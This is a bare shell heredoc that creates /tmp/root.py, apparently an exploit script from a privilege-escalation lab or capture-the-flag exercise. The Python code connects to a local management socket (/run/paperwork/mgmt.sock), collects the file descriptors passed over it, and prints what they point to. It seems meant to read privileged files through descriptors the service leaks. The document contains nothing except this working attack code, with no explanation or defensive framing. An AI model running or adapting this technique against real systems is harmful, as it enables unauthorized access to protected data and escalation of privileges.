cat > /tmp/root.py <<'PY'
import socket
import array
import os

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")

fds = array.array("i")

msg, ancdata, flags, addr = s.recvmsg(
    4096,
    socket.CMSG_SPACE(2 * fds.itemsize)
)

for level, kind, data in ancdata:
    if level == socket.SOL_SOCKET and kind == socket.SCM_RIGHTS:
        usable = len(data) - (len(data) % fds.itemsize)
        fds.frombytes(data[:usable])

for fd in fds:
    print(os.pread(fd, 4096, 0).decode(errors="replace"))

s.close()
PY
